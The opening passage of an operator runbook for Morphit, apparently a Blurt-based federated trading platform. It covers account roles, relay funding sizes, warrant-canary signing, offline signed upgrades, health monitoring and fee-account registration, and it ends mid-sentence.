# Morphit — operator runbook

Practical procedures for keeping Morphit running. Written for the
person who has to do something at 2am when an alert fires, not
for the person reading casually. Short and procedural by design.

If in doubt: **stop, don't improvise**. Most Morphit operations
have a "wait and think" alternative. The only irreversible actions
are key rotations and on-chain broadcasts. See the "escalation"
section for who to contact.

**⚠ This document is a template for the canonical operator.
Community operators running their own instances should adapt
paths, account names, and contact details to their own setup
before relying on any of it.**

> **First time setting up a Morphit instance?** This document is
> the reference manual, not the walkthrough. If you've never run
> a server before, start with [`RUN-A-MORPHIT-NODE.md`](./RUN-A-MORPHIT-NODE.md)
> — it's an ELI5 companion that walks you from zero to a running
> instance, with copy-paste commands and explanations of every
> step. Come back here once your instance is running and you
> need the operational reference content.
>
> **For experienced operators standing up an additional instance:**
> `scripts/vps-bootstrap.sh` (run once as root immediately after
> provisioning a fresh Ubuntu 24.04 host) bundles the host-prep
> steps from RUN-A-MORPHIT-NODE §5 — base packages, SSH hardening,
> UFW firewall, fail2ban, unattended-upgrades, unprivileged service
> users — into one idempotent script. It does NOT install Node,
> PostgreSQL, nginx, or any Morphit code; those steps remain
> manual so you can pick the versions and tunings appropriate to
> your host. Re-discovered — the script existed but
> wasn't documented anywhere; manual-first setup is still the
> recommended path for first-time operators.

---

## Contents

0. [Initial account setup — names, roles, and tradeoffs](#0-initial-account-setup--names-roles-and-tradeoffs)
0a. [Initial account funding — the relay needs BLURT to operate](#0a-initial-account-funding--the-relay-needs-blurt-to-operate)
1. [Recurrent BLURT top-up setup (one-time)](#1-recurrent-blurt-top-up-setup-one-time)
2. [Relay account funding — weekly ACT minting REMOVED](#2-relay-account-funding--the-weekly-act-minting-ceremony-is-removed)
3. [Relay reboot](#3-relay-reboot)
4. [Responding to a witness fee change alert](#4-responding-to-a-witness-fee-change-alert)
5. [Responding to a relay-queue-stuck alert](#5-responding-to-a-relay-queue-stuck-alert)
6. [Responding to a signup velocity spike](#6-responding-to-a-signup-velocity-spike)
6a. [Moderating accounts — reviewing flags and blocking](#6a-moderating-accounts--reviewing-flags-and-blocking)
7. [Suspected relay compromise](#7-suspected-relay-compromise)
8. [Owner-key rotation ceremony](#8-owner-key-rotation-ceremony)
9. [Paper-key backup protocol](#9-paper-key-backup-protocol)
10. [Escalation](#10-escalation)
11. [Running integration tests](#11-running-integration-tests)
12. [XMR viewkey pre-deploy check (retired)](#12-xmr-viewkey-pre-deploy-check-retired)
13. [Responding to a stale BLURT/USD price feed](#13-responding-to-a-stale-blurtusd-price-feed)
14. [Deployment topology requirement — apps MUST be behind a loopback proxy](#14-deployment-topology-requirement--apps-must-be-behind-a-loopback-proxy)
15. [Frontend CSP + security headers for operators](#15-frontend-csp--security-headers-for-operators)
16. [Operator-account balance alerts](#16-operator-account-balance-alerts)
17. [Relay origin allowlist — protecting your instance from billing drift](#17-relay-origin-allowlist--protecting-your-instance-from-billing-drift)
18. [Signup-drain prevention — the full defense stack](#18-signup-drain-prevention--the-full-defense-stack)
19. [Chat anti-spam (Finding H) — operational reference](#19-chat-anti-spam-finding-h--operational-reference)
20. [Attestation phase transition (Finding I)](#20-attestation-phase-transition-finding-i)
20b. [Schema v39 upgrade note — chat read-state is re-keyed, and the indexer cannot be rolled back over it](#20b-schema-v39-upgrade-note--chat-read-state-is-re-keyed-and-the-indexer-cannot-be-rolled-back-over-it)
21. [Schema v17 upgrade note — brief orderbook sequential-scan window](#21-schema-v17-upgrade-note--brief-orderbook-sequential-scan-window)
22. [Choosing Blurt RPC endpoints](#22-choosing-blurt-rpc-endpoints)
23. [The morphit.config.env file — operator-tunable knobs in one place](#23-the-morphitconfigenv-file--operator-tunable-knobs-in-one-place)
24. [HTTP/2 deployment requirement (Phase F.5 cross-page trade events)](#24-http2-deployment-requirement-phase-f5-cross-page-trade-events)
25. [Going live — staging procedure + chain-switch](#25-going-live--staging-procedure--chain-switch)
26. [Release signing (SHA-256 + GPG)](#26-release-signing-sha-256--gpg)
27. [Fees and rewards reference](#27-fees-and-rewards-reference)
28. [Operator-earnings monitoring](#28-operator-earnings-monitoring)
29. [Running a second instance — DO NOT share relay accounts](#29-running-a-second-instance--do-not-share-relay-accounts)
30. [Postgres provisioning — the password sentinel and the init script](#30-postgres-provisioning--the-password-sentinel-and-the-init-script)
31. [Daily DB backup automation](#31-daily-db-backup-automation)
32. [BunkerWeb — recommended WAF / reverse-proxy hardening](#32-bunkerweb--recommended-waf--reverse-proxy-hardening)
33. [Docker deployment — optional alternative to bare-metal](#33-docker-deployment--optional-alternative-to-bare-metal)
34. [UFW firewall + fail2ban — extended hardening](#34-ufw-firewall--fail2ban--extended-hardening)
35. [TLS auto-renewal — quick reference](#35-tls-auto-renewal--quick-reference)
36. [Warrant canary — weekly automated regeneration](#36-warrant-canary--weekly-automated-regeneration)
37. [Comprehensive server hardening — defense-in-depth checklist](#37-comprehensive-server-hardening--defense-in-depth-checklist)
38. [Diamond-hardened squatter defense — operator playbook](#38-diamond-hardened-squatter-defense--operator-playbook)
39. [Operating a home-hosted instance — concerns specific to running on residential internet](#39-operating-a-home-hosted-instance--concerns-specific-to-running-on-residential-internet)
40. [Treasury chain-pin + XMR per-payment proofs — broadcasting and verifying](#40-treasury-chain-pin--xmr-per-payment-proofs--broadcasting-and-verifying)
41. [Federation-cost attribution — only paying for ops served by YOUR instance](#41-federation-cost-attribution--only-paying-for-ops-served-by-your-instance)
Trade-only asset configuration — enabling/disabling tradable assets [(jump)](#trade-only-asset-configuration)
Payment-method configuration — enabling/disabling canonical payment methods incl. Barter [(jump)](#payment-method-configuration)
42. [Web Push notifications — VAPID setup and the push-sender worker](#42-web-push-notifications--vapid-setup-and-the-push-sender-worker)
43. [SEO override env vars — homepage title/description/keywords + Twitter card](#43-seo-override-env-vars--homepage-titledescriptionkeywords--twitter-card)
44. [User-side optional TOTP 2FA — operator-side notes](#44-user-side-optional-totp-2fa--operator-side-notes)
45. [MCP server — AI agent surface](#45-mcp-server--ai-agent-surface)
46. [Resetting the indexer database (schema drift after an upgrade)](#46-resetting-the-indexer-database-schema-drift-after-an-upgrade)
47. [Keeping the relay funded — low-BLURT notifications](#47-keeping-the-relay-funded--low-blurt-notifications)
48. [IPFS release hosting — every instance pins the signed release](#48-ipfs-release-hosting--every-instance-pins-the-signed-release)
49. [Advanced install paths — Ansible playbook or build-from-source](#49-advanced-install-paths--ansible-playbook-or-build-from-source)
50. [How your indexer treats the public Blurt RPC nodes (User-Agent + rate limits)](#50-how-your-indexer-treats-the-public-blurt-rpc-nodes-user-agent--rate-limits)
51. [Optional: censorship-resistant chain reads over hidden-service RPC](#51-optional-censorship-resistant-chain-reads-over-hidden-service-rpc)
52. [Fast-sync and the federation snapshot mirror](#52-fast-sync-and-the-federation-snapshot-mirror)
53. [Per-instance branding — your logo, icons and site name](#53-per-instance-branding--your-logo-icons-and-site-name)
54. [Offline notifications — the accounts your users' notes come from](#54-offline-notifications--the-accounts-your-users-notes-come-from)
55. [The Blurt Nodes page (/witnesses) — what your instance does for it](#55-the-blurt-nodes-page-witnesses--what-your-instance-does-for-it)
56. [Prices for the other coins (v1.23.2)](#56-prices-for-the-other-coins-v1232)
57. [Profile pictures across the site (v1.23.3)](#57-profile-pictures-across-the-site-v1233)

---

## 0. Initial account setup — names, roles, and tradeoffs

Read this before registering any Blurt accounts for your
instance. The choices you make here are permanent — Blurt
account names can't be renamed, and key rotations are
involved enough that you want to get the structure right
on the first try.

### How many accounts do you actually need?

Morphit uses three configurable roles. The canonical
operator (`morphit.io`) uses three distinct Blurt accounts
for them, but that's **not required** — the code reads each
role from an independent env var, so you can collapse any or
all of them.

| Role | Env var (indexer / relay) | What it does |
|---|---|---|
| **Operator** | `MORPHIT_INDEXER_OFFICIAL_ACCOUNT_NAME` | Signs release-discovery ops. Posting-key pubkey is pinned on each instance's frontend build. |
| **Relay** | (relay's own Blurt active key, unlocked at boot) | Pays, from its LIQUID balance, for what the instance gives users: new accounts (the chain's account-creation fee plus a little starter BLURT), welcome bonuses, low-balance dust refills and loyalty BP. Users' own ops are paid by the user's account (Blurt charges a small liquid per-op fee, not mana/RC; see docs/BLURT-CHAIN-MODEL.md). Hot wallet. |
| **Fees** | `MORPHIT_INDEXER_FEE_RECIPIENT` | Receives listing-fee BLURT transfers. Cold wallet in practice — operator sweeps periodically. |

**Why the canonical operator chose three separate accounts:**

- **Operator vs relay separation** keeps the relay's hot
  active key away from the operator's release-signing
  posting key. If the relay VPS is compromised, the
  attacker can burn BLURT on junk transactions but can't
  forge release-discovery ops claiming to be from the
  operator. The pinned `MORPHIT_OFFICIAL_POSTING_PUBKEY`
  in `$net/config.ts` makes this a hard wall.

- **Relay vs fees separation** keeps listing-fee income
  away from the hot wallet. If the relay VPS is
  compromised, the attacker doesn't automatically get the
  operator's accumulated fee revenue — they'd need to
  compromise `@morphit-fees`'s owner key too, which is
  held offline.

- **Operator vs fees separation** is the least important
  but still clarifies audit trails — when users inspect
  on-chain activity, `@morphit` only signs releases,
  `@morphit-fees` only receives transfers. Role purity
  makes "what happened and why" legible.

**Collapsing roles is defensible for small operators.**
The all-in-one variant (one account for all three) has a
much smaller blast radius if YOUR instance never grows
beyond you personally: less keys to track, one account to
fund, one to secure. The "relay + fees separate from
operator" middle variant is a common compromise — hot
wallet isolated from release-signing, but fee accumulation
in the same account that pays the per-op BLURT fee.

Pick the separation level that matches your threat model
and operational overhead tolerance. **You can always
start with one account and migrate to three later**, but
the migration means re-pinning pubkeys on all frontend
builds — coordinate with any other operators running your
config.

### Naming — the domain-prefix pattern

If you own a domain you're confident you'll hold long-term
and it fits Blurt's account-name constraints, using it as
your account prefix gives users a visible link between
your web presence and your on-chain identity. The
canonical operator did this:

- `morphit.io` → `@morphit`, `@morphit-relay`, `@morphit-fees`

A user seeing a `custom_json` op from `@morphit` can
immediately guess where to check what software that
op came from. If they see `@morphit-fees` as the recipient
of a fee transfer, the connection to morphit.io is
obvious without needing a directory lookup.

**Example mappings that work:**

- `peertrade.org` → `@peertrade`, `@peertrade-relay`, `@peertrade-fees`
- `swap.fi` → `@swap`, `@swap-relay`, `@swap-fees`
- `otc-corner.net` → `@otc-corner`, `@otc-corner-relay`
  (16 chars exactly — at the limit but legal),
  `@otc-corner-fees` (15 chars)

Adding role suffixes costs 6 chars (`-relay`) or 5 chars
(`-fees`) on top of your base name. A 10-char base is the
practical maximum if you want all three suffixes to fit
without abbreviation.

### Blurt account name constraints

Morphit's indexer validates account names against
`/^[a-z][a-z0-9.-]{1,14}[a-z0-9]$/`, which means:

- Length: **3 to 16 characters** total.
- First character: lowercase letter `a-z` (not a digit,
  a dot, or a hyphen).
- Middle characters: lowercase `a-z`, digits `0-9`, dot
  `.`, or hyphen `-`.
- Last character: lowercase `a-z` or a digit `0-9` — a
  name can't end in a dot or a hyphen.
- Permanent — once registered, the name exists forever
  and can't be renamed or transferred to a different
  identity without an ownership change ceremony.

The regex accepts a dot or hyphen in the middle (so a
dotted name like `alice.trade` is legal), but it's a
single flat pattern — it does not enforce Blurt's full
per-segment subaccount grammar. For a top-level operator
account, plain lowercase-plus-hyphen names are the
clearest choice; stick to the constraints above and
you'll be compatible with every Morphit handler.

**Domain patterns that DON'T fit:**

- Compound TLDs (`trade.example.co.uk` — 19 chars, over
  the 16-char cap).
- Domains with underscores or uppercase (not legal in
  Blurt names).
- Long brand names (`community-barter-exchange.com` — the
  base is 25 chars, well over the 16-char cap).
- Very short brands that can't accommodate role suffixes
  (an 11-char base can fit `-fees` but not `-relay`; a
  12+ char base can't fit either).

If your domain doesn't fit, pick a short memorable
alternative that you're prepared to keep indefinitely.
Treat the Blurt name like an ENS registration or a
ham-radio callsign — you're committing to it.

### The "what if I lose the domain" risk

Blurt accounts are permanent; domains are not. If you
register `@swap`/`@swap-relay`/`@swap-fees` based on
owning `swap.fi`, then let the domain lapse, a new
owner of `swap.fi` now has no legitimate connection to
your on-chain identity — but the chain still carries your
historical activity under those names, and you're stuck
with two options:

1. Keep operating under the now-misaligned names (users
   searching for `swap.fi` land on someone else's site,
   but your on-chain presence still says `@swap`).
2. Migrate to new account names (complicated: re-pin
   pubkeys across frontend builds, coordinate with any
   other operators, old accounts still show up in
   historical indexer data).

**Mitigations:**

- Register the domain for the longest term your registrar
  allows, and enable auto-renewal.
- Use a domain you're personally emotionally committed
  to, not one you picked on a whim.
- Consider registering the same brand across multiple
  TLDs to make takeover impersonation harder.
- If you're unsure about the long-term domain, use a
  generic account name unconnected to any specific
  domain — less shiny but robust against future rebrands.

### Setup checklist

Once you've decided on account names and separation
level:

1. Register each account via a Blurt account-creation
   service or community helper. Record the owner, active,
   posting, and memo keys for each in an offline backup
   (paper + encrypted digital copy).
2. Fund the operator and relay accounts with enough
   BLURT to cover initial per-op fees (Blurt charges a small
   liquid-BLURT fee per operation, not mana/RC) — the relay especially will be
   broadcasting on users' behalf.
3. Publish the operator's posting pubkey as
   `MORPHIT_OFFICIAL_POSTING_PUBKEY` in your frontend
   build's `$net/config.ts`. This is the release-signing
   pinned key — users' clients won't trust release
   announcements signed by any other key, so get this
   right on the first build.
4. Configure the indexer's `MORPHIT_INDEXER_FEE_RECIPIENT`
   and `MORPHIT_INDEXER_OFFICIAL_ACCOUNT_NAME` env vars
   to match.
5. Proceed to §0a (initial funding) and §1 (recurrent
   top-up setup), then §3 for relay reboot procedure.

---

## 0a. Initial account funding — the relay needs BLURT to operate

Your relay account needs BLURT on hand before launch.
This is the **single most common cause of failed
first-day launches** — operators assume the relay is
purely a service process and forget that it broadcasts
on-chain ops, which cost BLURT.

### Why the relay needs upfront BLURT

The relay performs four kinds of on-chain operations
that cost BLURT:

1. **Account creation for new user signups.**  The
   relay creates each account with a direct
   `account_create` op, paying the chain's
   `account_creation_fee` (currently **~100 BLURT**,
   witness-set; see §4 for the change-response
   runbook) **inline** from `@morphit-relay`'s liquid
   balance, which the chain burns. (Blurt disabled the
   Account-Creation-Token model at hard fork 2 —
   ADR-0010, as amended 2026-06; there is no minting.)

   **The 100 BLURT is spent at signup time, per
   account.**  Operator-side, the cost shows up as
   "keep the relay funded with enough liquid BLURT to
   cover expected signups."  100 BLURT × expected
   weekly signups is the load-bearing number for
   sizing.

2. **Welcome bonus + loyalty BP.**  Every user who
   completes their first trade and leaves feedback
   receives a 20 BLURT welcome bonus (10 liquid + 10
   vested) from your relay; the first verified
   BLURT-paid listing fee triggers a small loyalty
   BP delegation (default 1 BP, ~1 BLURT
   equivalent).  Per-user one-time cost — paid from
   the relay's running liquid balance at the moment
   the user earns it.

3. **Low-balance auto-refill (ADR-0010 §3).**  When a
   user runs low on BLURT (default threshold 1.5 BLURT,
   about seven short chat messages) and they've been active
   recently, your indexer signals the relay to top them up
   (default 2 BLURT, at most once per user every 3 days).
   "Active" means they posted a fee-paid order on your
   instance in the last 7 days, or your relay signed them
   up and they sent a chat message in that time (v1.24.10:
   before, a new member who only answered other people's
   orders was never topped up).  This keeps active users
   from getting stuck mid-trade because they ran out of
   chain gas.  This feature is **always on**: there is no
   switch to turn it off.
   `MORPHIT_INDEXER_LOW_BALANCE_REFILL_INTERVAL_MS` only sets how
   often the indexer scans (default every hour); it must be above 0
   — `0` stops the indexer from booting.

4. **Routine relay ops** — chat-identity
   registrations, feedback ops, signups failure
   compensations, etc.  These are small (sub-BLURT) but
   add up over thousands of users.

### How much to fund up front

The account-creation cost (~100 BLURT per signup,
paid inline) dominates. Size the relay's standing
liquid balance to cover roughly one week of signups —
the per-signup creation fee plus the welcome bonuses
/ refills paid from the relay's running balance:

| Use case | Approx cost breakdown | Suggested initial float |
|---|---|---|
| 1 signup | 100 BLURT fee + ~21 BLURT bonus | ~121 BLURT |
| 5 signups (quiet soft-launch with testers) | 500 BLURT fees + ~105 BLURT bonuses | **~700 BLURT** |
| 50 signups (first-week small) | 5,000 BLURT fees + ~1,050 BLURT bonuses | **~6,000 BLURT** |
| 100 signups (first-week medium) | 10,000 BLURT fees + ~2,100 BLURT bonuses | **~12,000 BLURT** |
| 100 signups + 100 low-balance refills | 10,000 BLURT fees + ~2,200 BLURT | **~12,500 BLURT** |

Operator-side this is "keep the relay funded with
enough liquid BLURT to cover next week's expected
signups plus the week's welcome bonuses + refills."
Top up via `recurrent_transfer` from a cold-key-funded
account (ADR-0010 §4) so you don't have to log in to
refill.

**Don't get caught short.**  An operator who funds
just 250 BLURT (the older "conservative"
figure, since corrected) cannot cover even 3 signups
at ~100 BLURT each, let alone a meaningful launch.
The old sizing-table figures (50/250/500 BLURT)
were based on a mistaken "~1 BLURT/signup" claim;
the canonical default is ~100 BLURT/signup
(`MORPHIT_INDEXER_ACCOUNT_CREATION_FEE_BLURT`
default 100, confirmed in
`apps/indexer/src/config/index.ts`).

You can top up any time without restart — the relay
checks its own balance and logs `relay_low_balance_for_signups`
(a CRITICAL Matrix alert) when it can no longer pay for a signup,
and `relay_balance_recovered` once it can again.

### Where to send the BLURT

Send to whichever account name you set as
`MORPHIT_RELAY_ACCOUNT` in your relay env.  The wizard
defaults this to `@morphit-relay`, but if you used a
different name (e.g. `@your-org-relay`), use that.

You can confirm your configured relay account at any
time with:
```bash
grep MORPHIT_RELAY_ACCOUNT /etc/morphit/relay.env
```

> **Running the on-chain `morphit-ops` commands on a systemd deploy:**
> `payment-method`, `register`, and `show-key` read
> `MORPHIT_RELAY_ACCOUNT` and the relay's key file
> (`MORPHIT_RELAY_ACTIVE_KEY_FILE`) from `morphit.env`. On a systemd
> install that file is sourced only by the unit — not by your
> interactive shell — and is usually root-owned, so run these with
> **sudo**, on your server. They are tagged `(needs sudo)` in the menu
> when you open it without sudo, and `morphit-ops` loads `morphit.env` +
> `morphit.config.env` from the install root by itself, so `sudo
> morphit-ops payment-method …` works without sourcing anything first.
>
> `payment-method add` and `remove` sign with the relay account's
> **active** key, the same key file `register` signs with (a
> `MORPHIT_OPERATOR_POSTING_KEY_FILE` you set yourself is still used
> instead, when set). Your indexer accepts a payment-method change only
> from the account it treats as this instance's operator:
> `MORPHIT_INDEXER_OPERATOR_ACCOUNT_NAME` (else
> `MORPHIT_INDEXER_OFFICIAL_ACCOUNT_NAME`) in the indexer's settings. If
> that is a different account from `MORPHIT_RELAY_ACCOUNT`, the command
> says so before it asks anything and sends nothing: set
> `MORPHIT_INDEXER_OPERATOR_ACCOUNT_NAME` to your relay account in
> `/etc/morphit/indexer.env`, then, on your server,
> `sudo systemctl restart morphit-indexer`.

### Funding the @morphit account (~10 BLURT, small fixed cost)

The `@morphit` account is the **trust-anchor account**
that signs the canonical `morphit_release_v1` op, which
pins BTC + XMR treasury addresses on chain.  Posting key
stays on the operator's personal laptop, OFF the
morphit.io production box — only the signed serialized
op is copied to a place where the broadcast can happen.

The **warrant canary** is a separate primitive — a
PGP-signed file served at `/canary.txt` (from the
frontend's `build/` dir), signed with the operator's
PGP key.  **Sign it on your OWN machine (your laptop),
not the server, and upload the signed file to the
server's `apps/web/build/`.  A server-side cron is a
FLAW:** a seized box would keep auto-signing "all-clear"
canaries forever, silently turning the canary into a
lie.  Off-server signing makes it go stale exactly when
it should — if you're compelled and gagged, if something
happens to you, or if the box is seized without your key.
The canary does NOT consume `@morphit` BLURT; it lives
off-chain and uses a PGP keypair, not the Blurt posting key.

**Setting it up (guided).**  `scripts/canary/setup.sh`
walks you through the whole thing once and then keeps the
canary fresh on a weekly timer, so it is not an ongoing
chore.  Run it from the machine you want to sign on; it
asks which of two deployments you have:

- **Home hosting (local)** — Morphit runs on this same
  machine.  The canary is signed here and copied straight
  into the served `build/` dir.  Understand the trade-off:
  signing on the served box means a seizure of that box
  could forge future canaries.  For the strongest canary,
  sign from a separate machine (the remote mode below).
- **Remote server (VPS)** — Morphit runs elsewhere.  You
  sign on your admin machine (key OFF the server) and the
  script uploads the signed file to the server's
  `apps/web/build/`.  This is the recommended arrangement.

If you have no PGP key yet the script offers to create one.
Your public key is staged in `~/.morphit/canary/pgp_keys.asc`
and every refresh copies it into the served `build/` dir next
to the canary (served at `/pgp_keys.asc`, which readers verify
the signature against).  Morphit itself ships no key there: an
instance serves only the key its operator publishes.  After setup,
the weekly refresh lives at `~/.morphit/update-canary.sh`.

**After a `morphit-ops upgrade`** the served `build/` dir is
new; the upgrade puts the canary you signed back into it,
unchanged, and names the refresh only when that canary runs
out within days, or it could not put the canary or its
public key back (upgrades run by v1.21.7 and earlier did not
put it back, and always printed this reminder):

```
bash ~/.morphit/update-canary.sh
```

That rebuild runs as root (`sudo morphit-ops`), so vite
recreates `apps/web/build` **root-owned** — but a remote
(VPS) canary uploads `canary.txt` + `pgp_keys.asc` into that
dir over SSH as your non-root app user.  To keep the refresh
from failing with `Permission denied` after each upgrade,
`morphit-ops upgrade` now restores the dir's ownership once
the build finishes: it re-applies whatever non-root owner the
dir already had (falling back to the install-dir owner), so
the served dir stays writable for the upload.  If your very
first setup on a fresh box hits `Permission denied` (the
initial build left `build/` root-owned before any upgrade ran
the restore), fix it once with
`sudo chown -R <your-ssh-user> /opt/morphit/apps/web/build`
and it persists across future upgrades from then on.

**Offline upgrade (cable unplugged).**  A node must never be
forced online to upgrade.  On a box with no internet, download
the self-contained `morphit-<ver>-offline.tar.gz` **and its
`.asc` signature** on another machine, copy both over, and run
`sudo morphit-ops upgrade --from-file=/path/to/morphit-<ver>-offline.tar.gz`
(or set `MORPHIT_UPGRADE_TARBALL` to that path — handy for a
scripted/cron offline upgrade).  This skips all network
discovery and download: the tarball's signature is verified
against the release-signer keys shipped in the install
(`.forgejo/release-signers/*.asc`), and an **unsigned** tarball
is **refused** — with no reachable primary there is no anchored
hash to fall back on, so a GPG signature is mandatory (the same
"standalone-mirror-safe" trust rule the online path uses when
the primary is unreachable).  The bundle's prebuilt
`node_modules` (marked `.morphit-bundle-complete`) means the
rebuild skips `npm ci`, so it reaches no registry either — the
entire upgrade completes with the network cable unplugged. The
release's bundle is built by the release job without Docker, and its
SHA-256 is in @morphit's signed on-chain record: it carries `node_modules`, the
prebuilt frontend and the canonical tarball (and Node/Kubo where
they are downloaded), but no apt packages and no Docker images. A
fully offline FRESH install therefore needs the appliance bundle,
built with `bash scripts/build-offline-bundle.sh` on an Ubuntu 24.04
machine with Docker; upgrades from the release bundle need neither.

**Offline drop-dir + auto-fallback.**  Instead of passing
`--from-file` each time, drop the signed tarball (+ its `.asc`)
into the offline release dir — `<installDir>-offline` (e.g.
`/opt/morphit-offline`) by default, overridable with
`MORPHIT_OFFLINE_RELEASE_DIR`.  The main menu then shows
**● update available (offline tarball ready)** on its own (the
version is read from the filename), and a normal `morphit-ops
upgrade` FALLS BACK to that signed tarball automatically whenever
every network source is unreachable — so an upgrade begun online
still finishes offline if the link drops mid-run.  An unsigned
tarball in the dir is ignored (offline installs require a
signature).

**Machine-readable health (`morphit-ops health --json`).**  The
health view is also emitted as JSON for monitoring:
`morphit-ops health --json` prints one object with `indexer`,
`relay`, `system` (cpu/mem/disk), `services`, `backups`,
`canary`, and `ipfs_seeding` (the IPFS pin + IPNS-rebroadcast
state — `ok`/`degraded`/`down`/`not-configured`).  Point Zabbix
at it — run it on a timer into a file, or via an agent — and
alert on any section leaving its healthy state.  Host-level
operational detail is deliberately kept OUT of the public
`/v1/health` (a public federation probe should not learn your
backups are failing or your disk is full); use `--json` locally
(or over SSH) for the full picture.

**Which disk the `system.disk_*` figure measures.**  It reports
the filesystem holding your node's DATA — the unbounded grower
(Postgres / the chain index) — not always `/`.  The guided
install sets `MORPHIT_HEALTH_DISK_PATH` to the Postgres data
directory's parent, so `statfs` resolves it to whichever mount
holds the DB.  On a single-volume box that's the same as `/`; on
a **split-volume** node (a dedicated data mount) it tracks the
volume that actually fills, instead of cheerfully reporting a
comfortable `/`.  If your data lives elsewhere, set an absolute
path:

```
# /etc/morphit/indexer.env
MORPHIT_HEALTH_DISK_PATH=/mnt/morphit-data
```

A bad value safely falls back to `/`, so the figure never blanks.

**Third-party resilience.**  The freshness proofs embedded
in every canary — the Blurt and Bitcoin chain heads and a
news headline — are fetched with wide failover so a single
provider outage can't stall the weekly refresh.  The Blurt
head rotates across the canonical RPC list and, if every
node fails, asks the hidden ones through Tor / i2pd
(v1.21.15); the Bitcoin
head hops across five independent explorers (Blockstream,
mempool.space, Blockchain.com, Blockchair, BlockCypher),
and when every one of them fails it asks the onion and
I2P explorers through the box's Tor proxy / i2pd, all at
once, and uses the first head two of them agree on (v1.21.15);
the news line falls through six independent feeds, then the
newsrooms' onion feeds through Tor (the BBC's by default,
`MORPHIT_CANARY_ONION_NEWS_RSS`; v1.21.15).  The
Bitcoin head and news line are SECONDARY to the Blurt head,
so even if every one of their providers is unreachable the
canary still signs (recording them as unavailable) instead
of dying.

Pre-fund `@morphit` with **~10 BLURT** before launch.
This is a small fixed cost, not signup-rate-dependent:

- Initial `morphit_release_v1` broadcast — sub-BLURT.
- Subsequent re-pins (rare: only when treasury
  addresses rotate or the frontend hash manifest
  changes) — sub-BLURT each.

Rounding up generously to ~10 BLURT covers many years
of releases with comfortable headroom.  Most operators
won't need to top this up for years.

### Funding the fees account (and whether it needs BLURT)

The `@morphit-fees` account (or whatever you set as
`MORPHIT_INDEXER_FEE_RECIPIENT`) **receives** BLURT-paid
listing fees and **has no signing key on any
production box** — it's genuinely receive-only.  No
upfront BLURT funding required.

As a federated operator you **earn 90% of the BLURT
listing fees** paid on your instance (the remaining 10%
goes to the canonical project treasury), so this is where
your revenue lands — set it to an account you control.
The split happens **at payment time**: each user's fee
transaction pays 90% straight into this account and 10%
to the canonical `@morphit-fees`, in the same transaction,
so your share arrives directly within one Blurt block — no
forwarding step, nobody to trust to remit it later.  You
enter the account during `morphit-ops init` (step "Fees
account") and can change it any time with `morphit-ops
edit` → **Fees account** (or by editing
`MORPHIT_INDEXER_FEE_RECIPIENT` directly and restarting
the indexer).

**Across instances (v1.20.0).** Your fees account is also published in your on-chain registration (`sudo morphit-ops register` does it; upgrades re-publish it for you when needed). Other Morphit instances accept the 90 % share of fees your users pay only at the account in that registration, so if you change it, re-register — `sudo morphit-ops edit` → **Fees account** offers to do it. Once it is registered, your users' EARLIER orders appear on the other instances too — including those paid on v1.19 before you ever registered a fees account — provided the order is still live and its 90 % went to the first fees account you register; every upgraded instance re-checks them from the chain within minutes of your registration landing. Orders whose 90 % went to a fees account you switched away from before registering stay on your instance only, so if you plan to change your fees account, upgrade first (details: FEES-AND-REWARDS.md, "Orders paid before the operator registered"). On the server,
`sudo morphit-ops status` → "Fees account (federation)" shows whether
your registration carries the account — which is what makes other
instances accept it (`/v1/instance` reports the same as
`fee_recipient_registered`; `null` = could not tell). **From
2026-11-01 00:00 UTC (by block time; v1.21.18) your own indexer
accepts the 90 % share only at a registered fees account too**, and
while your account is verified unregistered `/v1/instance` advertises
the Morphit treasury as `fee_recipient`, so your users pay their
whole fee there (one transfer, accepted everywhere) until you
register (§40.7, "The same fee rules on every node"). `sudo morphit-ops register` prints `Fees account: @…` before
it broadcasts. Every `morphit-ops upgrade` runs "the fees-account
registration heal": if this node is registered and its on-chain
registration lacks or differs from the resolved fees account, it
re-publishes the registration unattended (exactly the payload this
indexer last applied — `/v1/operator-registration/<account>` — plus
`fee_recipient`) and reads it back; otherwise it prints one line telling
you to run `sudo morphit-ops register` on the server. From v1.24.13 it
does this too when you SET the shared Morphit treasury as your fees
account (a site that set none merely falls back to it and is left alone):
every instance accepts that account either way, but the Operators page
counts your site's BLURT fees only once the registration names it.

**Fallback / safety.** If you leave
`MORPHIT_INDEXER_FEE_RECIPIENT` empty or set it to a
malformed Blurt account name, the indexer does **not**
crash — it logs a `fee_recipient_invalid` warning at boot
and falls back to the canonical `@morphit-fees` treasury.
The frontend reads the resolved account from
`/v1/instance`, so it always pays fees to exactly the
account your indexer verifies against (they can never
drift apart).  If you see fees you expected arriving at
`@morphit-fees` instead of your own account, check that
boot warning — your configured name was rejected.

**However:** the account must exist on chain before any
listing fees can land in it.  Default
`@morphit-fees` already exists on canonical morphit.io.
If you set a custom fees account name, ensure that
account is created on Blurt before your first listing
fee tries to deliver there — otherwise the user's
fee transfer fails, the order doesn't promote to
`verified`, and you have a confused user.

### Quick reference: all three Morphit accounts

| Account | Role | Upfront funding | Signing key location |
|---|---|---|---|
| `@morphit` | Trust anchor (release pin) | ~10 BLURT | Operator's laptop (OFF prod) |
| `@morphit-relay` | Service account (account-creation fees + bonuses + refills + payouts) | ~700 BLURT (testers) – ~12,000 BLURT (100 signups/week) | Encrypted keystore on the prod box (`MORPHIT_RELAY_ACTIVE_KEY_FILE`, `/etc/morphit/relay.keystore` on a guided/Ansible install), mode 0600 |
| `@morphit-fees` | Receive-only treasury | ~0 BLURT | Not on any production box |

The `@morphit-relay` figure dominates because of the
~100 BLURT chain account-creation fee the relay pays
inline per signup, plus the 4 BLURT it sends each new account.
Plan ~104 BLURT per expected signup plus a safety margin.

### Long-term funding — see §1

§0a is about getting enough BLURT in the relay
account to launch.  §1 covers the recurrent-transfer
mechanism for keeping the relay topped up over time
without manual intervention.

### Monitoring the relay balance

The `/v1/health?verbose=1` endpoint exposes the
relay's last-known balance under
`diagnostics.operator_balances[] | select(.role == "relay")
| .last_observed_blurt` (the scanner reports one entry per
configured operator account; `relay` and `fees` are the
two default roles).  Add this to your monitoring; alert
when it falls below your refill threshold, or when the
matching entry's `below_threshold` flag goes true.  See
`docs/POST-LAUNCH-WEEK-ONE.md` for sample monitoring
scripts.

> **Verbose mode requires an env opt-in.**  Every
> `/v1/health?verbose=1` reference in the operator docs
> assumes you've set `MORPHIT_INDEXER_VERBOSE_HEALTH=true`
> in `/etc/morphit/indexer.env`.  Without it, `?verbose=1`
> returns the same minimal `{ok}` payload as the plain
> endpoint — by design (audit finding NEW-9-8: verbose
> mode is operator-opt-in to keep attackers from timing
> drain attempts against unhardened instances).  Surfaced
